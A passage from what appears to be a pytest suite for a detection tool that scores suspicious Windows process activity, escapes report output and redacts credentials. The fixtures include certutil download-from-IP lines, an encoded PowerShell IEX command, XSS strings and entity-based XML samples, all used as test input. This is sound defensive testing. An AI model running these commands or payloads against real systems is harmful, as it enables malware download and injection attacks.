    huge = tmp_path / "huge.csv"
    huge.write_text(
        "Image,CommandLine" + nl + "powershell.exe," + "A" * (2 * 1024 * 1024) + nl,
        encoding="utf-8",
    )
    try:
        load_events_from_path(str(huge))
    except ValueError as exc:
        assert "invalid CSV" in str(exc)
    else:  # pragma: no cover
        raise AssertionError("expected ValueError for an absurd field size")


# ---------------------------------------------------------------------------
# Console safety and CLI option bounds
# ---------------------------------------------------------------------------


def test_safe_helper_neutralises_rich_markup_brackets():
    assert _safe("[bold]x[/bold]") == "(bold)x(/bold)"
    assert _safe("plain") == "plain"
    assert _safe(None) == ""


def test_console_report_cannot_be_styled_by_telemetry(capsys):
    report = build_report([_event(host="[red]ws[/red]", account="[link=http://x]a[/link]")])
    lotl_console_report(report, brief=True)
    out = capsys.readouterr().out
    assert "(red)ws(/red)" in out
    assert "[red]ws" not in out


def test_cli_lotl_brief_skips_detail_blocks(tmp_path):
    events = _write_events(
        tmp_path,
        {
            "timestamp": _ts(0),
            "host": "ws-1",
            "account": ACCT,
            "image": PS,
            "parent_image": WINWORD,
            "command_line": ENC_PS,
        },
    )
    result = _invoke(["lotl", "--events", str(events), "--brief"])
    assert result.exit_code == 0, result.output
    assert "LotL findings" in result.output
    assert "Hypothesis:" not in result.output


def test_cli_rejects_out_of_range_options():
    assert _invoke(["lotl", "--demo", "--min-score", "200"]).exit_code == 2
    assert _invoke(["lotl", "--demo", "--window-days", "0"]).exit_code == 2


# ---------------------------------------------------------------------------
# HTML report and SARIF severity metadata
# ---------------------------------------------------------------------------


def test_html_report_is_self_contained_and_structured():
    page = lotl_to_html(demo_report())
    assert page.startswith("<!DOCTYPE html>")
    assert "<script" not in page.lower()
    # Self-contained: no scripts, stylesheets, images or remote imports.
    assert "<link" not in page.lower()
    assert "<img" not in page.lower()
    assert "@import" not in page.lower()
    assert "Findings" in page
    assert "ATT&amp;CK techniques" in page
    assert "not verdicts" in page


def test_html_report_escapes_hostile_telemetry():
    report = build_report([_event(host="<script>alert(1)</script>", account='"><img src=x>')])
    page = lotl_to_html(report)
    assert "<script>alert(1)</script>" not in page
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in page
    assert "<img src=x>" not in page


def test_html_report_includes_attack_techniques_and_chains():
    page = lotl_to_html(demo_report())
    assert "T1105" in page
    assert "execution chains" not in page.lower() or "Possible execution chains" in page


def test_sarif_rules_carry_security_severity_for_github():
    doc = json.loads(lotl_to_sarif(demo_report()))
    rules = doc["runs"][0]["tool"]["driver"]["rules"]
    assert rules and all("security-severity" in r["properties"] for r in rules)
    assert all("helpUri" in r for r in rules)
    results = doc["runs"][0]["results"]
    assert all("security-severity" in r["properties"] for r in results)


def test_loaders_tolerate_a_utf8_bom(tmp_path):
    nl = chr(10)
    csv_path = tmp_path / "bom.csv"
    csv_path.write_text(
        "Time,Computer,Image,CommandLine"
        + nl
        + "2026-12-01T00:00:00Z,ws-1,powershell.exe,powershell -enc SQBFAFgA"
        + nl,
        encoding="utf-8-sig",
    )
    events = load_events_from_path(str(csv_path))
    assert events[0].host == "ws-1"
    assert events[0].timestamp == "2026-12-01T00:00:00Z"

    jsonl_path = tmp_path / "bom.jsonl"
    jsonl_path.write_text('{"host":"ws-2","image":"cmd.exe"}' + nl, encoding="utf-8-sig")
    assert load_events_from_path(str(jsonl_path))[0].host == "ws-2"


def test_cli_demo_rejects_a_malformed_baseline(tmp_path):
    bad = tmp_path / "bad-baseline.json"
    bad.write_text("{not json", encoding="utf-8")
    assert _invoke(["lotl", "--demo", "--baseline-file", str(bad)]).exit_code == 2


def test_cli_demo_accepts_a_supplied_baseline(tmp_path):
    baseline = tmp_path / "baseline.json"
    baseline.write_text(
        json.dumps({"window_days": 30, "occurrences": {}, "parents": {}}), encoding="utf-8"
    )
    result = _invoke(["lotl", "--demo", "--baseline-file", str(baseline), "--brief"])
    assert result.exit_code == 0, result.output


# ---------------------------------------------------------------------------
# Published JSON Schema (docs/lotl.schema.json)
# ---------------------------------------------------------------------------


def _schema_errors(value, schema, path="$"):
    """Tiny validator for the JSON Schema subset used by our published schema."""
    errors = []
    if "const" in schema and value != schema["const"]:
        errors.append(f"{path}: expected {schema['const']!r}, got {value!r}")
    if "enum" in schema and value not in schema["enum"]:
        errors.append(f"{path}: {value!r} not in {schema['enum']}")
    expected = schema.get("type")
    if expected:
        checks = {
            "object": isinstance(value, dict),
            "array": isinstance(value, list),
            "string": isinstance(value, str),
            "integer": isinstance(value, int) and not isinstance(value, bool),
            "number": isinstance(value, (int, float)) and not isinstance(value, bool),
            "boolean": isinstance(value, bool),
        }
        if not checks[expected]:
            errors.append(f"{path}: expected {expected}, got {type(value).__name__}")
            return errors
    if isinstance(value, dict):
        for key in schema.get("required", []):
            if key not in value:
                errors.append(f"{path}: missing required {key}")
        properties = schema.get("properties", {})
        for key, sub in properties.items():
            if key in value:
                errors.extend(_schema_errors(value[key], sub, f"{path}.{key}"))
        extra = schema.get("additionalProperties")
        if isinstance(extra, dict):
            for key, item in value.items():
                if key not in properties:
                    errors.extend(_schema_errors(item, extra, f"{path}.{key}"))
    if isinstance(value, list) and "items" in schema:
        for index, item in enumerate(value):
            errors.extend(_schema_errors(item, schema["items"], f"{path}[{index}]"))
    if isinstance(value, str) and "pattern" in schema and not re.search(schema["pattern"], value):
        errors.append(f"{path}: {value!r} does not match {schema['pattern']}")
    if isinstance(value, (int, float)) and not isinstance(value, bool):
        if "minimum" in schema and value < schema["minimum"]:
            errors.append(f"{path}: {value} < minimum {schema['minimum']}")
        if "maximum" in schema and value > schema["maximum"]:
            errors.append(f"{path}: {value} > maximum {schema['maximum']}")
    return errors


def _published_schema():
    path = Path(__file__).resolve().parents[1] / "docs" / "lotl.schema.json"
    return json.loads(path.read_text(encoding="utf-8"))


def test_reports_match_the_published_json_schema():
    schema = _published_schema()
    reports = [
        demo_report(),
        build_report([]),
        build_report(demo_events(), demo_baseline(), include_unmapped=True, dedupe=True),
        build_report(
            demo_events(),
            demo_baseline(),
            allowlist=[{"host": "ws-042"}],
            filters={"hosts": ["ws-042"], "since": "2026-12-01T00:00:00Z"},
        ),
    ]
    for report in reports:
        assert _schema_errors(report, schema) == []


def test_schema_documents_every_top_level_key_the_report_emits():
    schema = _published_schema()
    documented = set(schema["properties"])
    emitted = set(build_report(demo_events(), demo_baseline()))
    # events_scanned is added by the CLI only, and is documented for consumers.
    assert emitted <= documented, sorted(emitted - documented)


def test_events_mapped_counts_catalog_binaries_not_findings():
    events = [
        _event(),
        _event(image="C:/Program Files/Vendor/tool.exe", command_line="tool --run"),
    ]
    report = build_report(events, include_unmapped=True)
    assert report["events_total"] == 2
    assert report["events_mapped"] == 1
    assert len(report["findings"]) == 2


# ---------------------------------------------------------------------------
# Baseline management: merge, drift and provenance
# ---------------------------------------------------------------------------


def test_baseline_merge_sums_counts():
    first = Baseline()
    first.occurrences[("h", "u", "powershell")] = 2
    first.parents[("h", "u", "powershell", "explorer.exe")] = 2

    second = Baseline()
    second.occurrences[("h", "u", "powershell")] = 3
    second.occurrences[("h", "u", "certutil")] = 1
    second.parents[("h", "u", "certutil", "winword.exe")] = 1

    merged = first.merge(second)
    assert merged is first
    assert merged.occurrences[("h", "u", "powershell")] == 5
    assert merged.occurrences[("h", "u", "certutil")] == 1
    assert ("h", "u", "certutil", "winword.exe") in merged.parents


def test_baseline_drift_reports_all_three_changes():
    previous = Baseline()
    previous.occurrences[("h", "u", "powershell")] = 1
    previous.parents[("h", "u", "powershell", "explorer.exe")] = 1

    current = Baseline()
    current.occurrences[("h", "u", "certutil")] = 2
    current.parents[("h", "u", "certutil", "winword.exe")] = 2

    drift = baseline_drift(previous, current)
    assert drift["counts"] == {"appeared": 1, "disappeared": 1, "new_parents": 1}
    assert drift["appeared"][0]["binary"] == "certutil"
    assert drift["appeared"][0]["count"] == 2
    assert drift["disappeared"][0]["binary"] == "powershell"
    assert drift["new_parents"][0]["parent"] == "winword.exe"


def test_baseline_drift_identical_baselines_are_empty():
    baseline = Baseline()
    baseline.occurrences[("h", "u", "powershell")] = 4
    drift = baseline_drift(baseline, Baseline().merge(baseline))
    assert drift["counts"] == {"appeared": 0, "disappeared": 0, "new_parents": 0}
    assert drift["appeared"] == []


def test_baseline_drift_output_is_bounded():
    previous = Baseline()
    current = Baseline()
    for index in range(30):
        current.occurrences[("h", "u", f"bin{index}")] = 1
    drift = baseline_drift(previous, current, limit=10)
    assert drift["counts"]["appeared"] == 30
    assert len(drift["appeared"]) == 10


def test_report_exposes_provenance_and_drift():
    report = build_report(
        [],
        baseline_drift={"counts": {"appeared": 1, "disappeared": 0, "new_parents": 0}},
    )
    assert report["tool_version"]
    assert isinstance(report["baseline_generated_at"], str)
    assert report["baseline_drift"]["counts"]["appeared"] == 1


def test_cli_merges_multiple_baseline_files(tmp_path):
    def _baseline_file(name, count):
        path = tmp_path / name
        path.write_text(
            json.dumps(
                {"window_days": 120, "occurrences": {"ws-1|" + ACCT + "|powershell": count}}
            ),
            encoding="utf-8",
        )
        return path

    first = _baseline_file("a.json", 1)
    second = _baseline_file("b.json", 1)
    events = _write_events(
        tmp_path,
        {
            "timestamp": _ts(1),
            "host": "ws-1",
            "account": ACCT,
            "image": PS,
            "parent_image": EXPLORER,
            "command_line": "powershell -NoProfile",
        },
    )
    result = _invoke(
        [
            "lotl",
            "--events",
            str(events),
            "--baseline-file",
            str(first),
            "--baseline-file",
            str(second),
            "-f",
            "json",
        ]
    )
    assert result.exit_code == 0, result.output
    payload = _json_from(result.output)
    keys = {signal["key"] for signal in payload["findings"][0]["signals"]}
    # 1 + 1 summed to 2, so the event is not "rare" any more.
    assert "baseline_rare" not in keys


def test_cli_compare_baseline_emits_drift(tmp_path):
    previous = tmp_path / "previous.json"
    previous.write_text(
        json.dumps({"window_days": 120, "occurrences": {"ws-1|" + ACCT + "|powershell": 3}}),
        encoding="utf-8",
    )
    events = _write_events(
        tmp_path,
        {
            "timestamp": _ts(1),
            "host": "ws-1",
            "account": ACCT,
            "image": r"C:\Windows\System32\certutil.exe",
            "parent_image": EXPLORER,
            "command_line": "certutil -urlcache -f http://1.2.3.4/a.exe a.exe",
        },
    )
    result = _invoke(
        [
            "lotl",
            "--events",
            str(events),
            "--compare-baseline",
            str(previous),
            "-f",
            "json",
        ]
    )
    assert result.exit_code == 0, result.output
    payload = _json_from(result.output)
    drift = payload["baseline_drift"]
    assert drift["counts"]["appeared"] >= 1
    assert any(row["binary"] == "certutil" for row in drift["appeared"])


# ---------------------------------------------------------------------------
# XML / Sysmon input
# ---------------------------------------------------------------------------

_SYSMON_XML = """<?xml version="1.0" encoding="utf-8"?>
<Events>
  <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
    <System>
      <EventID>1</EventID>
      <Computer>ws-042.corp.local</Computer>
    </System>
    <EventData>
      <Data Name="UtcTime">2026-12-01 08:12:44.123</Data>
      <Data Name="Image">{ps}</Data>
      <Data Name="ParentImage">{word}</Data>
      <Data Name="CommandLine">powershell.exe -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIAA=</Data>
      <Data Name="User">CORP\\jdoe</Data>
    </EventData>
  </Event>
  <Event>
    <System><EventID>1</EventID><Computer>ws-042</Computer></System>
    <EventData>
      <Data Name="UtcTime">2026-12-01 09:00:00.000</Data>
      <Data Name="Image">C:/Windows/System32/cmd.exe</Data>
      <Data Name="CommandLine">cmd /c whoami</Data>
      <Data Name="User">CORP/svc</Data>
    </EventData>
  </Event>
</Events>
"""


def test_load_events_from_xml_maps_sysmon_fields(tmp_path):
    path = tmp_path / "events.xml"
    path.write_text(_SYSMON_XML.format(ps=PS, word=WINWORD), encoding="utf-8")
    events = load_events_from_path(str(path))
    assert len(events) == 2
    first, second = events
    assert first.host == "ws-042.corp.local"
    assert first.account == r"CORP\jdoe"
    assert first.image == PS
    assert first.executable == "powershell.exe"
    assert first.parent_image == WINWORD
    assert first.parent_executable == "winword.exe"
    assert first.timestamp.startswith("2026-12-01 08:12:44")
    assert second.host == "ws-042"
    assert second.account == "CORP/svc"


def test_xml_events_are_scored(tmp_path):
    path = tmp_path / "events.xml"
    path.write_text(_SYSMON_XML.format(ps=PS, word=WINWORD), encoding="utf-8")
    events = load_events_from_path(str(path))
    verdict = evaluate(events[0])
    assert verdict.score >= 80
    assert verdict.decoded_preview and "IEX" in verdict.decoded_preview


def test_xml_with_dtd_is_rejected(tmp_path):
    path = tmp_path / "evil.xml"
    path.write_text(
        '<?xml version="1.0"?>\n'
        '<!DOCTYPE lolz [<!ENTITY lol "lol">]>\n'
        "<Events><Event><EventData>&lol;</EventData></Event></Events>",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="DTD/ENTITY"):
        load_events_from_path(str(path))


def test_malformed_xml_reports_a_clear_error(tmp_path):
    path = tmp_path / "broken.xml"
    path.write_text("<Events><Event>", encoding="utf-8")
    with pytest.raises(ValueError, match="invalid XML"):
        load_events_from_path(str(path))


_SECURITY_4688_XML = r"""<?xml version="1.0"?>
<Events>
  <Event>
    <System><EventID>4688</EventID><Computer>srv-01</Computer></System>
    <EventData>
      <Data Name="SubjectUserName">CORP\dba</Data>
      <Data Name="NewProcessName">{ps}</Data>
      <Data Name="ParentProcessName">{cmd}</Data>
      <Data Name="ProcessCommandLine">certutil.exe -urlcache -f http://10.0.0.5/a.exe a.exe</Data>
      <Data Name="UtcTime">2026-12-01 11:00:00.000</Data>
    </EventData>
  </Event>
</Events>
"""


def test_security_4688_xml_field_names_are_mapped(tmp_path):
    path = tmp_path / "4688.xml"
    path.write_text(_SECURITY_4688_XML.format(ps=PS, cmd=CMD), encoding="utf-8")
    event = load_events_from_path(str(path))[0]
    assert event.host == "srv-01"
    assert event.account == r"CORP\dba"
    assert event.image == PS
    assert event.parent_image == CMD
    assert event.timestamp.startswith("2026-12-01 11:00:00")
    verdict = evaluate(event)
    assert verdict.score >= 60
    assert "T1105" in verdict.techniques


# One line per shape the redaction must survive: bare, double-, single- and
# backslash-escaped quotes, `=`, `:` and space separators, flags, environment
# assignments, JSON payloads and authorization headers.
_REDACTION_VARIANTS = [
    ('powershell.exe -Password=hunter7', "hunter7"),
    ('powershell.exe -Password:"hunter two"', "hunter two"),
    ("powershell.exe -Password:'hunter two'", "hunter two"),
    (r'powershell.exe -Password=\"hunter two\"', "hunter two"),
    ('powershell.exe -Password="hunter', "hunter"),
    (r'powershell.exe -Password=\"hunter two\" PASSWORD="env secret"', "env secret"),
    (r'powershell.exe -Password=\"hunter two\" PASSWORD="env secret"', "hunter two"),
    ("powershell.exe --password hunter7", "hunter7"),
    ('powershell.exe --password "hunter two"', "hunter two"),
    ("powershell.exe -token:hunter7", "hunter7"),
    ("cmd /c set PASSWORD=hunter7", "hunter7"),
    ('cmd /c set PASSWORD="hunter two"', "hunter two"),
    ('cmd /c set PASSWORD="hunter&two"', "hunter&two"),
    ('curl -H "Authorization: Bearer hunter7" https://x.test', "hunter7"),
    (
        "curl -H 'proxy-authorization: Basic dXNlcjpwYXNz' https://x.test",
        "dXNlcjpwYXNz",
    ),
    ("set HTTP_AUTHORIZATION=Bearer hunter7", "hunter7"),
    ('curl -d \'{"password":"hunter two"}\' https://x.test', "hunter two"),
    (r'curl -d "{\"password\":\"hunter two\"}" https://x.test', "hunter two"),
    (r'curl -d "{\"api-key\":\"hunter two\"}" https://x.test', "hunter two"),
    ('curl -d \'{"password":hunter7}\' https://x.test', "hunter7"),
    # Secrets passed by indirection: the value lives in a variable that is
    # only referenced where the secret is consumed.
    (r"$t='hunter two'; Invoke-RestMethod -Token $t", "hunter two"),
    (r'$t="hunter two"; Invoke-RestMethod -Token $t', "hunter two"),
    (r"$t=\"hunter two\"; Invoke-RestMethod -Token $t", "hunter two"),
    (r"$t=hunter7; Invoke-RestMethod -Token $t", "hunter7"),
]


@pytest.mark.parametrize(("line", "secret"), _REDACTION_VARIANTS)
def test_no_secret_survives_a_quoted_or_escaped_variant(line, secret):
    from depdrift.lotl import redact_command_line

    redacted = redact_command_line(line)
    assert secret not in redacted
    assert "<redacted>" in redacted


def test_redact_command_line_removes_values_but_keeps_flags():
    from depdrift.lotl import redact_command_line

    line = redact_command_line(
        "curl https://alice:hunter2@example.test/x --password hunter2 --api-key=abc123"
    )
    assert "hunter2" not in line
    assert "abc123" not in line
    assert "--password <redacted>" in line
    assert "--api-key=<redacted>" in line
    assert "https://<redacted>@example.test/x" in line


def test_redact_command_line_handles_quoted_and_colon_separated_values():
    from depdrift.lotl import redact_command_line

    line = redact_command_line(
        "powershell.exe -Password:\"hunter two\" "
        "--token='abc 123' -ApiKey=\"xyz 789\" PASSWORD=\"env secret\""
    )
    for secret in ("hunter", "two", "abc", "123", "xyz", "789", "env secret"):
        assert secret not in line
    assert "-Password:<redacted>" in line
    assert "--token=<redacted>" in line
    assert "-ApiKey=<redacted>" in line
    assert "PASSWORD=<redacted>" in line


def test_redact_command_line_covers_authorization_headers():
    from depdrift.lotl import redact_command_line

    header = redact_command_line('curl -H "Authorization: Bearer abc123def" https://x.test')
    assert "abc123def" not in header
    assert "Authorization:" in header

    basic = redact_command_line(
        "curl -H 'proxy-authorization: Basic dXNlcjpwYXNz' https://x.test"
    )
    assert "dXNlcjpwYXNz" not in basic

    assert "abc123def" not in redact_command_line(
        "cmd /c set HTTP_AUTHORIZATION=Bearer abc123def"
    )
    assert "abc123def" not in redact_command_line(
        "powershell.exe --authorization=Bearer abc123def"
    )

    ordinary = r'msiexec /q /i x.msi TRANSFORMS="\\\\srv\\share\\t.mst"'
    assert redact_command_line(ordinary) == ordinary


def test_redact_command_line_covers_json_payload_secrets():
    from depdrift.lotl import redact_command_line

    escaped = redact_command_line(
        r'curl -d "{\"password\":\"hunter two\"}" https://x.test'
    )
    assert "hunter two" not in escaped
    assert "password" in escaped

    plain = redact_command_line('curl -d \'{"api-key":"abc 123"}\' https://x.test')
    assert "abc 123" not in plain


def test_quoted_credentials_are_redacted_in_reports():
    event = _event(
        image=PS,
        parent=WINWORD,
        command_line=(
            'powershell.exe -Command "vbscript" -Password="hunter two" '
            "PASSWORD='env secret' --api-key=\"abc 123\""
        ),
    )
    report = build_report([event], baseline=_baseline(event))
    rendered = lotl_to_json(report) + lotl_to_html(report)
    for secret in ("hunter two", "env secret", "abc 123"):
        assert secret not in rendered
    assert "<redacted>" in rendered


def test_command_line_credentials_are_redacted_in_reports():
    event = _event(
        image=PS,
        parent=WINWORD,
        command_line=(
            "powershell.exe -Command Invoke-WebRequest "
            "https://alice:hunter2@example.test/x -Password hunter2 "
            "--api-key=abc123 --token topsecret"
        ),
    )
    report = build_report([event], baseline=_baseline(event))
    rendered = " ".join(
        [
            json.dumps(report),
            lotl_to_json(report),
            lotl_to_jsonl(report),
            lotl_to_csv(report),
            lotl_to_html(report),
            lotl_to_sarif(report),
            lotl_to_markdown(report),
        ]
    )
    for secret in ("hunter2", "abc123", "topsecret"):
        assert secret not in rendered
    assert "<redacted>" in rendered


def test_malformed_json_telemetry_raises_a_clear_error(tmp_path):
    path = tmp_path / "events.json"
    path.write_text('{"image": "cmd.exe", ', encoding="utf-8")
    with pytest.raises(ValueError, match="invalid JSON"):
        load_events_from_path(str(path))

    # A JSON-lines file still tolerates individual bad lines when at least one
    # record parses.
    jsonl = tmp_path / "events.jsonl"
    jsonl.write_text('{"image": "cmd.exe"}\n{broken\n', encoding="utf-8")
    assert len(load_events_from_path(str(jsonl))) == 1


def test_xml_dtd_hidden_after_a_long_comment_is_rejected(tmp_path):
    padding = " " * 9000
    path = tmp_path / "evil.xml"
    path.write_text(
        '<?xml version="1.0"?>\n'
        f"<!--{padding}-->\n"
        '<!DOCTYPE lolz [<!ENTITY lol "lol">]>\n'
        "<Events></Events>\n",
        encoding="utf-8",
    )
    with pytest.raises(ValueError, match="DTD/ENTITY"):
        load_events_from_path(str(path))
